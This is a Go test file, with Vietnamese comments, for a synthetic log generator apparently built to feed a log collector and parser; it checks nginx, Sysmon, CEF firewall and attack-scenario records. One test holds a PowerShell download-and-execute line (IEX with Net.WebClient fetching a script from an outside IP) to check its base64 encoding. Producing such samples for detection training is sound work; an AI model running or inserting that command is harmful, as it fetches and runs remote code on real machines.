package loggen

import (
	"encoding/base64"
	"encoding/json"
	"math/rand/v2"
	"regexp"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

var t0 = time.Date(2026, 11, 25, 9, 0, 0, 0, ict)

// Bất biến quan trọng nhất của ngày 1: Message KHÔNG chứa xuống dòng. Ngày 2
// collector tách bản ghi bằng '\n' (LF framing); một '\n' lọt vào giữa message
// sẽ cắt một bản ghi thành hai. Test này chạy nhiều bản ghi để bắt cả trường
// hợp hiếm.
func TestSources_KhongCoXuongDong(t *testing.T) {
	rng := rand.New(rand.NewPCG(1, 2))
	for _, ws := range DefaultSources() {
		for range 2000 {
			r := ws.Source.Next(t0, "acme", rng)
			if strings.ContainsAny(r.Message, "\r\n") {
				t.Fatalf("%s sinh message có xuống dòng: %q", r.Kind, r.Message)
			}
		}
	}
}

func TestSources_TruongBatBuoc(t *testing.T) {
	rng := rand.New(rand.NewPCG(1, 2))
	for _, ws := range DefaultSources() {
		src := ws.Source
		// t.Run tạo test con; tên hiện trong output: TestSources_TruongBatBuoc/sshd
		t.Run(string(src.Kind()), func(t *testing.T) {
			for range 500 {
				r := src.Next(t0, "acme", rng)
				switch {
				case r.Kind != src.Kind():
					t.Fatalf("Kind = %q, muốn %q", r.Kind, src.Kind())
				case r.Tenant != "acme":
					t.Fatalf("Tenant = %q", r.Tenant)
				case !r.Time.Equal(t0):
					t.Fatalf("Time = %v, muốn %v", r.Time, t0)
				case r.Host == "" || r.App == "" || r.Message == "":
					t.Fatalf("thiếu trường: %+v", r) // %+v in struct kèm tên field
				case r.Scenario != "":
					t.Fatalf("traffic nền không được mang nhãn kịch bản: %q", r.Scenario)
				}
			}
		})
	}
}

// Kiểm tra từng nguồn sinh ĐÚNG định dạng của nó. Ngày 5 ta viết parser cho
// các định dạng này; nếu bộ sinh sai định dạng thì parser có đúng cũng vô ích.

// Biểu thức chính quy cho định dạng combined. Backtick giúp khỏi escape '\'.
var combinedRe = regexp.MustCompile(
	`^\S+ - - \[\d{2}/\w{3}/\d{4}:\d{2}:\d{2}:\d{2} [+-]\d{4}\] "(GET|POST) \S+ HTTP/1\.1" \d{3} \d+ "[^"]*" "[^"]*"$`)

func TestNginx_DinhDangCombined(t *testing.T) {
	rng := rand.New(rand.NewPCG(3, 4))
	for range 1000 {
		r := Nginx{}.Next(t0, "acme", rng)
		if !combinedRe.MatchString(r.Message) {
			t.Fatalf("không đúng định dạng combined: %s", r.Message)
		}
	}
}

func TestSysmon_JSONHopLe(t *testing.T) {
	rng := rand.New(rand.NewPCG(5, 6))
	for range 1000 {
		r := Sysmon{}.Next(t0, "acme", rng)
		var ev sysmonEvent
		if err := json.Unmarshal([]byte(r.Message), &ev); err != nil {
			t.Fatalf("JSON hỏng: %v\n%s", err, r.Message)
		}
		if ev.EventID != 1 && ev.EventID != 3 {
			t.Fatalf("EventID = %d, muốn 1 hoặc 3", ev.EventID)
		}
		if ev.Hostname != r.Host {
			t.Fatalf("Hostname trong JSON (%s) khác Host (%s)", ev.Hostname, r.Host)
		}
	}
}

func TestFirewall_DinhDangCEF(t *testing.T) {
	rng := rand.New(rand.NewPCG(7, 8))
	for range 1000 {
		r := Firewall{}.Next(t0, "acme", rng)
		// 7 trường header + extension = 8 phần khi tách theo '|'.
		// (Dữ liệu sinh ra không chứa '|' cần escape nên tách thẳng được.)
		parts := strings.Split(r.Message, "|")
		if len(parts) != 8 || parts[0] != "CEF:0" {
			t.Fatalf("CEF sai cấu trúc (%d phần): %s", len(parts), r.Message)
		}
		for _, key := range []string{"rt=", " src=", " dst=", " spt=", " dpt=", " act="} {
			if !strings.Contains(parts[7], key) {
				t.Fatalf("extension thiếu %q: %s", key, parts[7])
			}
		}
	}
}

func TestCEFEscape(t *testing.T) {
	if got, want := cefHeader(`a|b\c`), `a\|b\\c`; got != want {
		t.Errorf("cefHeader = %q, muốn %q", got, want)
	}
	if got, want := cefExt("a=b\\c\nd"), `a\=b\\c\nd`; got != want {
		t.Errorf("cefExt = %q, muốn %q", got, want)
	}
}

func TestScenarios(t *testing.T) {
	for _, sc := range DefaultScenarios() {
		t.Run(sc.Name, func(t *testing.T) {
			rng := rand.New(rand.NewPCG(9, 10))
			recs := sc.Build(t0, "acme", rng)
			if len(recs) == 0 {
				t.Fatal("kịch bản không sinh bản ghi nào")
			}
			prev := t0
			for i, r := range recs {
				if r.Scenario != sc.Name {
					t.Errorf("bản ghi %d mang nhãn %q, muốn %q", i, r.Scenario, sc.Name)
				}
				if !r.Time.After(prev) && (i == 0 || !r.Time.Equal(prev)) {
					t.Errorf("bản ghi %d có Time %v không sau %v", i, r.Time, prev)
				}
				if strings.ContainsAny(r.Message, "\r\n") {
					t.Errorf("bản ghi %d có xuống dòng", i)
				}
				prev = r.Time
			}
			if _, ok := ScenarioByName(sc.Name); !ok {
				t.Errorf("ScenarioByName(%q) không tìm thấy", sc.Name)
			}
		})
	}
}

// Giải mã ngược để chắc chắn chuỗi -enc chạy được thật trên PowerShell:
// base64 → UTF-16LE → chuỗi gốc.
func TestEncodePowershell_GiaiMaNguocDuoc(t *testing.T) {
	const script = "IEX (New-Object Net.WebClient).DownloadString('http://5.188.1.2/a.ps1')"
	raw, err := base64.StdEncoding.DecodeString(encodePowershell(script))
	if err != nil {
		t.Fatal(err)
	}
	if len(raw)%2 != 0 {
		t.Fatalf("UTF-16 phải có số byte chẵn, có %d", len(raw))
	}
	u := make([]uint16, len(raw)/2)
	for i := range u {
		u[i] = uint16(raw[2*i]) | uint16(raw[2*i+1])<<8
	}
	if got := string(utf16.Decode(u)); got != script {
		t.Errorf("giải mã ra %q, muốn %q", got, script)
	}
}

// Trọng số phải được tôn trọng: nguồn 3 phần phải ra gấp khoảng 3 lần nguồn 1 phần.
func TestPick_TheoTrongSo(t *testing.T) {
	sources := []WeightedSource{{Source: SSHD{}, Weight: 1}, {Source: Nginx{}, Weight: 3}}
	rng := rand.New(rand.NewPCG(11, 12))
	count := map[Kind]int{}
	const n = 40000
	for range n {
		count[pick(sources, 4, rng).Kind()]++
	}
	// Kỳ vọng 10000 và 30000; cho phép lệch 3%.
	if c := count[KindSSHD]; c < 9700 || c > 10300 {
		t.Errorf("sshd được chọn %d lần, kỳ vọng ~10000", c)
	}
}
